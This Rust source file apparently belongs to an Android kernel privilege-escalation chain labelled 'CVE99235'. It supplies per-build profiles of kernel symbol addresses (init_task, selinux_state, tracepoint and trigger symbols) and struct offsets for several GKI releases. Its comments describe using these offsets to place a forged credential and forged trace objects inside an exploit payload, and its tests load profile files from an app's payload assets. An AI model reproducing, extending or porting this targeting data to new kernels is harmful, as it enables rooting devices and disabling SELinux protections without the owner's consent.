// SPDX-License-Identifier: MPL-2.0
// Copyright (C) 2026 Aoki-Shinshi

//! Per-kernel links and native BTF layouts for the 99235 chain.
//!
//! With no provisions, the historical g142 defaults are retained. An explicit
//! profile is strict: links, release and every interpreted kernel offset are
//! required. Payload-internal forge slots remain fixed ABI; the only profile
//! selected payload slot is cred_off.

use std::collections::HashMap;
use std::fs;

pub const RELEASE_G142: &str = "6.12.58-android16-6-g142ddad31e60-abogki576095858-4k";

/// Target release for this adaptation: Android 15 GKI 6.6.139 (4K pages).
pub const RELEASE_TARGET: &str =
    "6.6.139-android15-8-g160d27909d27-abogki586174352-4k";

#[derive(Clone, Debug)]
pub struct Profile {
    // Target-native structure layout. These are kernel BTF byte offsets, not
    // offsets into the forged payload.
    pub task_cred: u64,
    pub task_real_cred: u64,
    pub task_tasks: u64,
    pub task_pid: u64,
    pub cred_usage: u64,
    pub cred_uid: u64,
    pub cred_gid: u64,
    pub cred_suid: u64,
    pub cred_sgid: u64,
    pub cred_euid: u64,
    pub cred_egid: u64,
    pub cred_fsuid: u64,
    pub cred_fsgid: u64,
    pub cred_security: u64,
    pub cred_user: u64,
    pub cred_user_ns: u64,
    pub cred_ucounts: u64,
    pub cred_group: u64,
    pub cred_cap_inh: u64,
    pub cred_cap_perm: u64,
    pub cred_cap_eff: u64,
    pub cred_cap_bset: u64,
    pub cred_cap_amb: u64,
    pub tef_call: u64,
    pub tef_tr: u64,
    pub tef_triggers: u64,
    pub tef_flags: u64,
    pub tef_sm_ref: u64,
    pub tef_tm_ref: u64,
    pub evd_list: u64,
    pub evd_priv: u64,
    pub evd_cmdops: u64,
    pub evd_named: u64,
    pub evd_name: u64,
    pub htd_file: u64,
    pub tec_class: u64,
    pub tec_tp: u64,
    pub tec_flags: u64,
    pub tclass_system: u64,
    pub tclass_probe: u64,
    pub tclass_reg: u64,
    pub tclass_fields: u64,
    pub fef_link: u64,
    pub fef_name: u64,
    pub fef_type: u64,
    pub fef_filter_type: u64,
    pub fef_offset: u64,
    pub fef_size: u64,
    pub fef_is_signed: u64,
    /// ftrace_event_field::len is absent on 5.15.194/197. The payload is
    /// zero-initialized, so an absent member is not written.
    pub fef_len: Option<u64>,
    pub tp_name: u64,
    pub tp_static_call_key: u64,
    pub tp_iterator: u64,
    pub tp_funcs: u64,
    pub tpf_func: u64,
    pub tpf_data: u64,
    pub tpf_prio: u64,
    /// sizeof(struct tracepoint_func), advances between the two forged entries.
    pub tpf_stride: u64,
    /// Selected fake-cred tail slot in the forged payload (fixed ABI region).
    pub cred_off: u64,
    pub release: String,
    pub trace_event_reg: u64,
    pub global_trace: u64,
    pub named_triggers: u64,
    pub trigger_hist_cmd: u64,
    pub init_task: u64,
    pub ok_to_free_tracepoints: u64,
    pub selinux_state: u64,
}

/// Required numeric profile keys, in struct order. fef_len is intentionally not
/// here: it is optional only because two 5.15 BTF layouts have no len member.
const REQUIRED_NUMERIC: [&str; 58] = [
    "task_cred", "task_real_cred", "task_tasks", "task_pid",
    "cred_usage", "cred_uid", "cred_gid", "cred_suid", "cred_sgid", "cred_euid",
    "cred_egid", "cred_fsuid", "cred_fsgid", "cred_security", "cred_user",
    "cred_user_ns", "cred_ucounts", "cred_group", "cred_cap_inh", "cred_cap_perm",
    "cred_cap_eff", "cred_cap_bset", "cred_cap_amb",
    "tef_call", "tef_tr", "tef_triggers", "tef_flags", "tef_sm_ref", "tef_tm_ref",
    "evd_list", "evd_priv", "evd_cmdops", "evd_named", "evd_name", "htd_file",
    "tec_class", "tec_tp", "tec_flags",
    "tclass_system", "tclass_probe", "tclass_reg", "tclass_fields",
    "fef_link", "fef_name", "fef_type", "fef_filter_type", "fef_offset", "fef_size", "fef_is_signed",
    "tp_name", "tp_static_call_key", "tp_iterator", "tp_funcs",
    "tpf_func", "tpf_data", "tpf_prio", "tpf_stride", "cred_off",
];

/// Link-time kallsyms addresses, required alongside the BTF offsets.
const REQUIRED_ADDRESSES: [&str; 7] = [
    "trace_event_reg", "global_trace", "named_triggers", "trigger_hist_cmd",
    "init_task", "ok_to_free_tracepoints", "selinux_state",
];

impl Profile {
    #[allow(dead_code)]
    pub fn g142() -> Self {
        Self {
            release: RELEASE_G142.to_string(),
            trace_event_reg: 0xffffffc0_8057ba20,
            global_trace: 0xffffffc0_826040e0,
            named_triggers: 0xffffffc0_826061f8,
            trigger_hist_cmd: 0xffffffc0_82606710,
            init_task: 0xffffffc0_8255dac0,
            ok_to_free_tracepoints: 0xffffffc0_827c0e24,
            selinux_state: 0xffffffc0_827e7a60,
            task_cred: 0x900, task_real_cred: 0x8f8, task_tasks: 0x638, task_pid: 0x708,
            cred_usage: 0, cred_uid: 8, cred_gid: 0x0c, cred_suid: 0x10, cred_sgid: 0x14,
            cred_euid: 0x18, cred_egid: 0x1c, cred_fsuid: 0x20, cred_fsgid: 0x24,
            cred_security: 0x80, cred_user: 0x88, cred_user_ns: 0x90, cred_ucounts: 0x98, cred_group: 0xa0,
            cred_cap_inh: 0x30, cred_cap_perm: 0x38, cred_cap_eff: 0x40, cred_cap_bset: 0x48, cred_cap_amb: 0x50,
            tef_call: 0x10, tef_tr: 0x28, tef_triggers: 0x38, tef_flags: 0x48, tef_sm_ref: 0x54, tef_tm_ref: 0x58,
            evd_list: 0x40, evd_priv: 0x30, evd_cmdops: 0x18, evd_named: 0x58, evd_name: 0x50,
            htd_file: 0xe0, tec_class: 0x10, tec_tp: 0x18, tec_flags: 0x60,
            tclass_system: 0, tclass_probe: 8, tclass_reg: 0x18, tclass_fields: 0x30,
            fef_link: 0, fef_name: 0x10, fef_type: 0x18, fef_filter_type: 0x20,
            fef_offset: 0x24, fef_size: 0x28, fef_is_signed: 0x2c, fef_len: Some(0x30),
            tp_name: 0, tp_static_call_key: 0x18, tp_iterator: 0x28, tp_funcs: 0x48,
            tpf_func: 0, tpf_data: 8, tpf_prio: 0x10, tpf_stride: 0x18, cred_off: 0x400,
        }
    }

    /// Link-time addresses and BTF layout of the target 6.6.139 kernel.
    pub fn target() -> Self {
        Self {
            release: RELEASE_TARGET.to_string(),
            trace_event_reg: 0xffffffc0_801811a8,
            global_trace: 0xffffffc0_82236fb0,
            named_triggers: 0xffffffc0_82239140,
            trigger_hist_cmd: 0xffffffc0_82239658,
            init_task: 0xffffffc0_8219e080,
            ok_to_free_tracepoints: 0xffffffc0_823c007c,
            selinux_state: 0xffffffc0_823db420,
            task_cred: 0x820, task_real_cred: 0x818, task_tasks: 0x550, task_pid: 0x618,
            cred_usage: 0, cred_uid: 8, cred_gid: 0x0c, cred_suid: 0x10, cred_sgid: 0x14,
            cred_euid: 0x18, cred_egid: 0x1c, cred_fsuid: 0x20, cred_fsgid: 0x24,
            cred_security: 0x80, cred_user: 0x88, cred_user_ns: 0x90, cred_ucounts: 0x98, cred_group: 0xa0,
            cred_cap_inh: 0x30, cred_cap_perm: 0x38, cred_cap_eff: 0x40, cred_cap_bset: 0x48, cred_cap_amb: 0x50,
            tef_call: 0x10, tef_tr: 0x28, tef_triggers: 0x38, tef_flags: 0x48, tef_sm_ref: 0x54, tef_tm_ref: 0x58,
            evd_list: 0x40, evd_priv: 0x30, evd_cmdops: 0x18, evd_named: 0x58, evd_name: 0x50,
            htd_file: 0xe0, tec_class: 0x10, tec_tp: 0x18, tec_flags: 0x60,
            tclass_system: 0, tclass_probe: 8, tclass_reg: 0x18, tclass_fields: 0x30,
            fef_link: 0, fef_name: 0x10, fef_type: 0x18, fef_filter_type: 0x20,
            fef_offset: 0x24, fef_size: 0x28, fef_is_signed: 0x2c, fef_len: Some(0x30),
            tp_name: 0, tp_static_call_key: 0x18, tp_iterator: 0x28, tp_funcs: 0x48,
            tpf_func: 0, tpf_data: 8, tpf_prio: 0x10, tpf_stride: 0x18, cred_off: 0x400,
        }
    }

    pub fn from_text(text: &str) -> Result<Self, String> {
        let mut profile = Self::g142();
        profile.release.clear();
        profile.fef_len = None;
        let mut nums: HashMap<String, u64> = HashMap::new();
        let mut release_seen = false;
        for (index, raw) in text.lines().enumerate() {
            let line = raw.trim();
            if line.is_empty() || line.starts_with('#') { continue; }
            let (key, value) = line.split_once('=')
                .ok_or_else(|| format!("profile line {} has no '='", index + 1))?;
            let key = key.trim();
            let value = value.trim();
            match key {
                "release" => {
                    if release_seen { return Err("profile duplicate key: release".to_string()); }
                    release_seen = true;
                    profile.release = value.to_string();
                }
                // Documentary; release is the actual compatibility key.
                "token" => {}
                _ => {
                    if !REQUIRED_NUMERIC.contains(&key) && !REQUIRED_ADDRESSES.contains(&key) && key != "fef_len" {
                        return Err(format!("profile unknown key: {key}"));
                    }
                    let parsed = parse_num(key, value)?;
                    if nums.insert(key.to_string(), parsed).is_some() {
                        return Err(format!("profile duplicate key: {key}"));
                    }
                }
            }
        }
        if profile.release.trim().is_empty() { return Err("profile missing release".to_string()); }
        let mut missing: Vec<&'static str> = Vec::new();
        macro_rules! take {
            ($field:ident) => {
                match nums.remove(stringify!($field)) {
                    Some(v) => profile.$field = v,
                    None => missing.push(stringify!($field)),
                }
            };
        }
        take!(task_cred); take!(task_real_cred); take!(task_tasks); take!(task_pid);
        take!(cred_usage); take!(cred_uid); take!(cred_gid); take!(cred_suid); take!(cred_sgid);
        take!(cred_euid); take!(cred_egid); take!(cred_fsuid); take!(cred_fsgid);
        take!(cred_security); take!(cred_user); take!(cred_user_ns); take!(cred_ucounts); take!(cred_group);
        take!(cred_cap_inh); take!(cred_cap_perm); take!(cred_cap_eff); take!(cred_cap_bset); take!(cred_cap_amb);
        take!(tef_call); take!(tef_tr); take!(tef_triggers); take!(tef_flags); take!(tef_sm_ref); take!(tef_tm_ref);
        take!(evd_list); take!(evd_priv); take!(evd_cmdops); take!(evd_named); take!(evd_name); take!(htd_file);
        take!(tec_class); take!(tec_tp); take!(tec_flags);
        take!(tclass_system); take!(tclass_probe); take!(tclass_reg); take!(tclass_fields);
        take!(fef_link); take!(fef_name); take!(fef_type); take!(fef_filter_type);
        take!(fef_offset); take!(fef_size); take!(fef_is_signed);
        take!(tp_name); take!(tp_static_call_key); take!(tp_iterator); take!(tp_funcs);
        take!(tpf_func); take!(tpf_data); take!(tpf_prio); take!(tpf_stride); take!(cred_off);
        take!(trace_event_reg); take!(global_trace); take!(named_triggers); take!(trigger_hist_cmd);
        take!(init_task); take!(ok_to_free_tracepoints); take!(selinux_state);
        if !missing.is_empty() {
            return Err(format!("profile missing keys: {}", missing.join(",")));
        }
        profile.fef_len = nums.remove("fef_len");
        if let Some(key) = nums.keys().next() {
            return Err(format!("profile unconsumed key: {key}"));
        }
        profile.validate_layout()?;
        Ok(profile)
    }

    /// Kernel offsets must be naturally aligned, nonzero unless the real
    /// field sits at byte zero, and lie inside that structure. The fake-cred
    /// payload slot must stay in the reserved [0x400,0x520) tail: lower bytes
    /// contain the forged trace objects, higher bytes the trigger strings.
    pub fn validate_layout(&self) -> Result<(), String> {
        fn check(name: &str, value: u64, align: u64, limit: u64, zero_ok: bool) -> Result<(), String> {
            if value % align != 0 || value >= limit || (value == 0 && !zero_ok) {
                return Err(format!("profile invalid kernel offset {name}={value:#x} (alignment {align}, limit {limit:#x})"));
            }
            Ok(())
        }
        macro_rules! check_fields {
            ($(($field:ident, $align:expr, $limit:expr, $zero:expr)),* $(,)?) => {{
                $( check(stringify!($field), self.$field, $align, $limit, $zero)?; )*
            }};
        }
        // task_struct: pointer/inline-list offsets; keep the historical 0x2000 bound.
        check_fields!(
            (task_cred, 8, 0x2001, false), (task_real_cred, 8, 0x2001, false),
            (task_tasks, 8, 0x2001, false), (task_pid, 4, 0x2001, false),
        );
        // cred: identity scalar prefix (4-byte atomic_t on old and 8-byte
        // atomic_long_t on new), then 64-bit capability words and pointers.
        check_fields!(
            (cred_usage, 4, 0xb8, true), (cred_uid, 4, 0xb8, false), (cred_gid, 4, 0xb8, false),
            (cred_suid, 4, 0xb8, false), (cred_sgid, 4, 0xb8, false), (cred_euid, 4, 0xb8, false),
            (cred_egid, 4, 0xb8, false), (cred_fsuid, 4, 0xb8, false), (cred_fsgid, 4, 0xb8, false),
            (cred_cap_inh, 8, 0xb8, false), (cred_cap_perm, 8, 0xb8, false),
            (cred_cap_eff, 8, 0xb8, false), (cred_cap_bset, 8, 0xb8, false), (cred_cap_amb, 8, 0xb8, false),
            (cred_security, 8, 0xb8, false), (cred_user, 8, 0xb8, false),
            (cred_user_ns, 8, 0xb8, false), (cred_ucounts, 8, 0xb8, false), (cred_group, 8, 0xb8, false),
        );
        // trace_event_file: 88 bytes on old kernels, 96 on new.
        check_fields!(
            (tef_call, 8, 0x60, false), (tef_tr, 8, 0x60, false), (tef_triggers, 8, 0x60, false),
            (tef_flags, 4, 0x60, false), (tef_sm_ref, 4, 0x60, false), (tef_tm_ref, 4, 0x60, false),
        );
        check_fields!(
            (evd_list, 8, 0x70, false), (evd_priv, 8, 0x70, false), (evd_cmdops, 8, 0x70, false),
            (evd_named, 8, 0x70, false), (evd_name, 8, 0x70, false), (htd_file, 8, 0x400, false),
        );
        // trace_event_call: 144 bytes old, 128 new. trace_event_class: 72 both.
        check_fields!(
            (tec_class, 8, 0x90, false), (tec_tp, 8, 0x90, false), (tec_flags, 8, 0x90, false),
            (tclass_system, 8, 0x48, true), (tclass_probe, 8, 0x48, false),
            (tclass_reg, 8, 0x48, false), (tclass_fields, 8, 0x48, false),
        );
        // ftrace_event_field: 48 bytes on 5.15, 56 on 6.1/6.6/6.12.
        check_fields!(
            (fef_link, 8, 0x38, true), (fef_name, 8, 0x38, false), (fef_type, 8, 0x38, false),
            (fef_filter_type, 4, 0x38, false), (fef_offset, 4, 0x38, false),
            (fef_size, 4, 0x38, false), (fef_is_signed, 4, 0x38, false),
        );
        if let Some(off) = self.fef_len {
            check("fef_len", off, 4, 0x38, false)?;
        }
        // tracepoint: 72 bytes old (funcs 0x40), 80 new (funcs 0x48).
        check_fields!(
            (tp_name, 8, 0x50, true), (tp_static_call_key, 8, 0x50, false),
            (tp_iterator, 8, 0x50, false), (tp_funcs, 8, 0x50, false),
        );
        // tracepoint_func: func/data/prio plus the BTF sizeof() stride (24).
        check_fields!(
            (tpf_func, 8, 0x18, true), (tpf_data, 8, 0x18, false), (tpf_prio, 4, 0x18, false),
        );
        if self.tpf_stride % 8 != 0 || self.tpf_stride < self.tpf_prio + 4 || self.tpf_stride >= 0x100 {
            return Err(format!("profile invalid tracepoint_func stride={:#x} (prio={:#x})", self.tpf_stride, self.tpf_prio));
        }

        if self.cred_off % 8 != 0 || self.cred_off < 0x400 {
            return Err(format!("profile invalid cred_off={:#x} (reserved tail starts at 0x400)", self.cred_off));
        }
        let cred_fields = [
            self.cred_usage, self.cred_uid, self.cred_gid, self.cred_suid, self.cred_sgid,
            self.cred_euid, self.cred_egid, self.cred_fsuid, self.cred_fsgid,
            self.cred_security, self.cred_user, self.cred_user_ns, self.cred_ucounts, self.cred_group,
            self.cred_cap_inh, self.cred_cap_perm, self.cred_cap_eff, self.cred_cap_bset, self.cred_cap_amb,
        ];
        let end = cred_fields.iter().copied().max().unwrap_or(0) + 8;
        if self.cred_off.checked_add(end).map_or(true, |v| v > 1600 || v > 0x520) {
            return Err(format!("profile cred_off={:#x} + fields end {:#x} exceed forged payload", self.cred_off, end));
        }
        Ok(())
    }

    pub fn load(path: &str) -> Result<Self, String> {
        let text = fs::read_to_string(path).map_err(|e| format!("profile {path}: {e}"))?;
        Self::from_text(&text).map_err(|e| format!("profile {path}: {e}"))
    }

    pub fn validate_release(&self, running: &str) -> Result<(), String> {
        let running = running.trim();
        if running.is_empty() { return Err("running kernel release is empty".to_string()); }
        if self.release.trim() != running {
            return Err(format!(
                "profile release mismatch: profile={} running={running}; refusing",
                self.release
            ));
        }
        Ok(())
    }

    pub fn load_for_release(path: &str, running: &str) -> Result<Self, String> {
        let profile = Self::load(path)?;
        profile.validate_release(running)?;
        Ok(profile)
    }

    /// Load the optional process profile. No profile and no require flag is
    /// the only path that returns Ok(None) and thereby selects g142 in main.
    pub fn from_env() -> Result<Option<Self>, String> {
        let path = match std::env::var("CVE99235_PROFILE") {
            Ok(path) if path.trim().is_empty() => return Err("CVE99235_PROFILE is empty; refusing default profile".to_string()),
            Ok(path) => Some(path),
            Err(std::env::VarError::NotPresent) => None,
            Err(std::env::VarError::NotUnicode(_)) => return Err("CVE99235_PROFILE is not valid UTF-8".to_string()),
        };
        let Some(path) = path else {
            if std::env::var("CVE99235_REQUIRE_PROFILE").map(|v| v.trim() == "1").unwrap_or(false) {
                return Err("CVE99235_REQUIRE_PROFILE=1 but CVE99235_PROFILE is not set; refusing".to_string());
            }
            return Ok(None);
        };
        let running = kernel_release()?;
        Self::load_for_release(path.trim(), &running).map(Some)
    }
}

fn parse_num(key: &str, value: &str) -> Result<u64, String> {
    let parsed = if let Some(hex) = value.strip_prefix("0x").or_else(|| value.strip_prefix("0X")) {
        u64::from_str_radix(hex, 16)
    } else {
        value.parse::<u64>()
    };
    parsed.map_err(|_| format!("profile key {key} has invalid integer '{value}'"))
}

#[repr(C)]
struct UtsName {
    sysname: [u8; 65], nodename: [u8; 65], release: [u8; 65],
    version: [u8; 65], machine: [u8; 65], domainname: [u8; 65],
}
#[cfg(any(target_os = "linux", target_os = "android"))]
extern "C" { fn uname(buf: *mut UtsName) -> i32; }

/// The App/shell supplies the exact release because Android can deny procfs.
pub fn running_release() -> Result<String, String> { kernel_release() }

fn kernel_release() -> Result<String, String> {
    match std::env::var("CVE99235_RELEASE") {
        Ok(release) if !release.trim().is_empty() => return Ok(release.trim().to_string()),
        Ok(_) => return Err("CVE99235_RELEASE is empty".to_string()),
        Err(std::env::VarError::NotPresent) => {}
        Err(std::env::VarError::NotUnicode(_)) => return Err("CVE99235_RELEASE is not valid UTF-8".to_string()),
    }
    #[cfg(any(target_os = "linux", target_os = "android"))]
    {
        let mut uts: UtsName = unsafe { std::mem::zeroed() };
        if unsafe { uname(&mut uts) } == 0 {
            let end = uts.release.iter().position(|&b| b == 0).unwrap_or(uts.release.len());
            let release = String::from_utf8_lossy(&uts.release[..end]).trim().to_string();
            if !release.is_empty() { return Ok(release); }
        }
    }
    fs::read_to_string("/proc/sys/kernel/osrelease").map(|v| v.trim().to_string()).ok()
        .filter(|v| !v.is_empty()).ok_or_else(|| "running kernel release unavailable".to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    const RELEASE_G52: &str = "6.12.81-android16-6-g52d15df5db87-abogki576042287-4k";
    const G52: &str = "release=6.12.81-android16-6-g52d15df5db87-abogki576042287-4k\n\
token=g52d15df5db87\n\
trace_event_reg=0xffffffc0805eb5f8\n\
global_trace=0xffffffc0827343d0\n\
named_triggers=0xffffffc082736518\n\
trigger_hist_cmd=0xffffffc082736a30\n\
init_task=0xffffffc08268d980\n\
ok_to_free_tracepoints=0xffffffc082907e2c\n\
selinux_state=0xffffffc08292ebc8\n\
task_cred=0x820\n\
task_real_cred=0x818\n\
task_tasks=0x550\n\
task_pid=0x618\n\
cred_usage=0x0\n\
cred_uid=0x8\n\
cred_gid=0xc\n\
cred_suid=0x10\n\
cred_sgid=0x14\n\
cred_euid=0x18\n\
cred_egid=0x1c\n\
cred_fsuid=0x20\n\
cred_fsgid=0x24\n\
cred_security=0x80\n\
cred_user=0x88\n\
cred_user_ns=0x90\n\
cred_ucounts=0x98\n\
cred_group=0xa0\n\
cred_cap_inh=0x30\n\
cred_cap_perm=0x38\n\
cred_cap_eff=0x40\n\
cred_cap_bset=0x48\n\
cred_cap_amb=0x50\n\
tef_call=0x10\n\
tef_tr=0x28\n\
tef_triggers=0x38\n\
tef_flags=0x48\n\
tef_sm_ref=0x54\n\
tef_tm_ref=0x58\n\
evd_list=0x40\n\
evd_priv=0x30\n\
evd_cmdops=0x18\n\
evd_named=0x58\n\
evd_name=0x50\n\
htd_file=0xe0\n\
tec_class=0x10\n\
tec_tp=0x18\n\
tec_flags=0x60\n\
tclass_system=0x0\n\
tclass_probe=0x8\n\
tclass_reg=0x18\n\
tclass_fields=0x30\n\
fef_link=0x0\n\
fef_name=0x10\n\
fef_type=0x18\n\
fef_filter_type=0x20\n\
fef_offset=0x24\n\
fef_size=0x28\n\
fef_is_signed=0x2c\n\
fef_len=0x30\n\
tp_name=0x0\n\
tp_static_call_key=0x18\n\
tp_iterator=0x28\n\
tp_funcs=0x48\n\
tpf_func=0x0\n\
tpf_data=0x8\n\
tpf_prio=0x10\n\
tpf_stride=0x18\n\
cred_off=0x400\n";

    #[test]
    fn g52_profile_has_the_exact_seven_links() {
        let p = Profile::from_text(G52).unwrap();
        assert_eq!(p.release, RELEASE_G52);
        assert_eq!(p.trace_event_reg, 0xffffffc0_805eb5f8);
        assert_eq!(p.global_trace, 0xffffffc0_827343d0);
        assert_eq!(p.named_triggers, 0xffffffc0_82736518);
        assert_eq!(p.trigger_hist_cmd, 0xffffffc0_82736a30);
        assert_eq!(p.init_task, 0xffffffc0_8268d980);
        assert_eq!(p.ok_to_free_tracepoints, 0xffffffc0_82907e2c);
        assert_eq!(p.selinux_state, 0xffffffc0_8292ebc8);
        assert!(p.validate_release(RELEASE_G52).is_ok());
    }

    #[test]
    fn wrong_release_is_rejected_without_fallback() {
        let p = Profile::from_text(G52).unwrap();
        let error = p.validate_release(RELEASE_G142).unwrap_err();
        assert!(error.contains("profile release mismatch"));
        assert!(error.contains(RELEASE_G52));
        assert!(error.contains(RELEASE_G142));
    }

    #[test]
    fn partial_or_missing_profile_is_an_error() {
        let partial = G52.replace("global_trace=0xffffffc0827343d0\n", "");
        let error = Profile::from_text(&partial).unwrap_err();
        assert!(error.contains("global_trace"));
        let missing = std::env::temp_dir().join(format!("cve99235-profile-definitely-missing-{}", std::process::id()));
        let error = Profile::load_for_release(&missing.to_string_lossy(), RELEASE_G52).unwrap_err();
        assert!(error.contains("profile"));
    }

    #[test]
    fn explicit_env_errors_never_fall_back() {
        static ENV_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());
        let _guard = ENV_LOCK.lock().unwrap();
        let dir = std::env::temp_dir().join(format!("cve99235-env-profile-{}", std::process::id()));
        fs::create_dir_all(&dir).unwrap();
        let path = dir.join("profile");
        fs::write(&path, G52).unwrap();
        // SAFETY: serialized test-only environment mutation, no device path.
        unsafe {
            std::env::set_var("CVE99235_PROFILE", &path);
            std::env::set_var("CVE99235_RELEASE", RELEASE_G142);
            std::env::set_var("CVE99235_REQUIRE_PROFILE", "1");
        }
        assert!(Profile::from_env().unwrap_err().contains("profile release mismatch"));
        unsafe { std::env::set_var("CVE99235_RELEASE", RELEASE_G52) };
        assert_eq!(Profile::from_env().unwrap().unwrap().trace_event_reg, 0xffffffc0_805eb5f8);
        unsafe { std::env::set_var("CVE99235_PROFILE", dir.join("missing")) };
        assert!(Profile::from_env().unwrap_err().contains("profile"));
        unsafe { std::env::remove_var("CVE99235_PROFILE") };
        assert!(Profile::from_env().unwrap_err().contains("CVE99235_REQUIRE_PROFILE=1"));
        unsafe {
            std::env::remove_var("CVE99235_REQUIRE_PROFILE");
            std::env::remove_var("CVE99235_RELEASE");
        }
        assert!(Profile::from_env().unwrap().is_none());
        let _ = fs::remove_file(path);
        let _ = fs::remove_dir(dir);
    }

    #[test]
    fn target_profile_has_the_extracted_links() {
        let p = Profile::target();
        assert_eq!(p.release, RELEASE_TARGET);
        assert_eq!(p.trace_event_reg, 0xffffffc0_801811a8);
        assert_eq!(p.global_trace, 0xffffffc0_82236fb0);
        assert_eq!(p.named_triggers, 0xffffffc0_82239140);
        assert_eq!(p.trigger_hist_cmd, 0xffffffc0_82239658);
        assert_eq!(p.init_task, 0xffffffc0_8219e080);
        assert_eq!(p.ok_to_free_tracepoints, 0xffffffc0_823c007c);
        assert_eq!(p.selinux_state, 0xffffffc0_823db420);
    }

    #[test]
    fn no_profile_defaults_are_the_original_g142_links() {
        let p = Profile::g142();
        assert_eq!(p.release, RELEASE_G142);
        assert_eq!(p.trace_event_reg, 0xffffffc0_8057ba20);
        assert_eq!(p.global_trace, 0xffffffc0_826040e0);
        assert_eq!(p.named_triggers, 0xffffffc0_826061f8);
        assert_eq!(p.trigger_hist_cmd, 0xffffffc0_82606710);
        assert_eq!(p.init_task, 0xffffffc0_8255dac0);
        assert_eq!(p.ok_to_free_tracepoints, 0xffffffc0_827c0e24);
        assert_eq!(p.selinux_state, 0xffffffc0_827e7a60);
    }

    #[test]
    fn shipped_layouts_are_strictly_parsed_and_profile_driven() {
        let g142 = Profile::from_text(include_str!(concat!(env!("CARGO_MANIFEST_DIR"), "/../../extract-kit/app/src/main/assets/payload/ek99235/profiles/ek99235-g142ddad31e60.profile"))).unwrap();
        assert_eq!((g142.task_tasks, g142.task_pid, g142.task_cred, g142.task_real_cred), (0x638, 0x708, 0x900, 0x8f8));
        assert_eq!((g142.cred_cap_perm, g142.cred_cap_eff), (0x38, 0x40));
        assert_eq!((g142.cred_uid, g142.cred_euid, g142.cred_fsuid, g142.cred_fsgid), (8, 0x18, 0x20, 0x24));
        assert_eq!((g142.tef_sm_ref, g142.tef_tm_ref, g142.tec_flags), (0x54, 0x58, 0x60));
        assert_eq!((g142.tp_funcs, g142.tpf_stride, g142.fef_len), (0x48, 0x18, Some(0x30)));
        let g160 = Profile::from_text(include_str!(concat!(env!("CARGO_MANIFEST_DIR"), "/../../extract-kit/app/src/main/assets/payload/ek99235/profiles/ek99235-g160d27909d27.profile"))).unwrap();
        assert_eq!((g160.task_tasks, g160.task_pid, g160.task_cred, g160.task_real_cred), (0x550, 0x618, 0x820, 0x818));
        let g52 = Profile::from_text(include_str!(concat!(env!("CARGO_MANIFEST_DIR"), "/../../extract-kit/app/src/main/assets/payload/ek99235/profiles/ek99235-g52c266270871.profile"))).unwrap();
        assert_eq!((g52.task_real_cred, g52.cred_uid, g52.tec_flags, g52.tp_funcs), (0x838, 4, 0x70, 0x40));
        let g17 = Profile::from_text(include_str!(concat!(env!("CARGO_MANIFEST_DIR"), "/../../extract-kit/app/src/main/assets/payload/ek99235/profiles/ek99235-g17aaa32c57d4.profile"))).unwrap();
        assert_eq!((g17.tef_sm_ref, g17.tef_tm_ref, g17.fef_len, g17.fef_is_signed), (0x50, 0x54, Some(0x30), 0x2c));
        // 5.15 has no ftrace_event_field::len; absence must remain semantic zero.
        let g515 = Profile::from_text(include_str!(concat!(env!("CARGO_MANIFEST_DIR"), "/../../extract-kit/app/src/main/assets/payload/ek99235/profiles/ek99235-gd1cdcc28f0f7.profile"))).unwrap();
        assert_eq!((g515.cred_uid, g515.tec_flags, g515.tp_funcs, g515.fef_len), (4, 0x70, 0x40, None));
    }

    #[test]
    fn missing_unaligned_or_overflowing_layout_is_rejected() {
        let missing = G52.replace("cred_cap_eff=0x40\n", "");
        assert!(Profile::from_text(&missing).unwrap_err().contains("cred_cap_eff"));
        let missing_new = G52.replace("tef_sm_ref=0x54\n", "");
        assert!(Profile::from_text(&missing_new).unwrap_err().contains("tef_sm_ref"));
        let bad_align = G52.replace("task_pid=0x618", "task_pid=0x619");
        assert!(Profile::from_text(&bad_align).unwrap_err().contains("invalid kernel offset task_pid"));
        let bad_scalar = G52.replace("cred_euid=0x18", "cred_euid=0x19");
        assert!(Profile::from_text(&bad_scalar).unwrap_err().contains("invalid kernel offset cred_euid"));
        let overlap = G52.replace("cred_off=0x400", "cred_off=0x3f0");
        assert!(Profile::from_text(&overlap).unwrap_err().contains("invalid cred_off"));
        let overflow = G52.replace("cred_off=0x400", "cred_off=0x600");
        assert!(Profile::from_text(&overflow).unwrap_err().contains("exceed forged payload"));
        let bad_stride = G52.replace("tpf_stride=0x18", "tpf_stride=0x14");
        assert!(Profile::from_text(&bad_stride).unwrap_err().contains("tracepoint_func stride"));
        let duplicate = format!("{G52}tef_sm_ref=0x54\n");
        assert!(Profile::from_text(&duplicate).unwrap_err().contains("duplicate key"));
        let unknown = format!("{G52}sig_enforce=0x1\n");
        assert!(Profile::from_text(&unknown).unwrap_err().contains("unknown key"));
    }
}
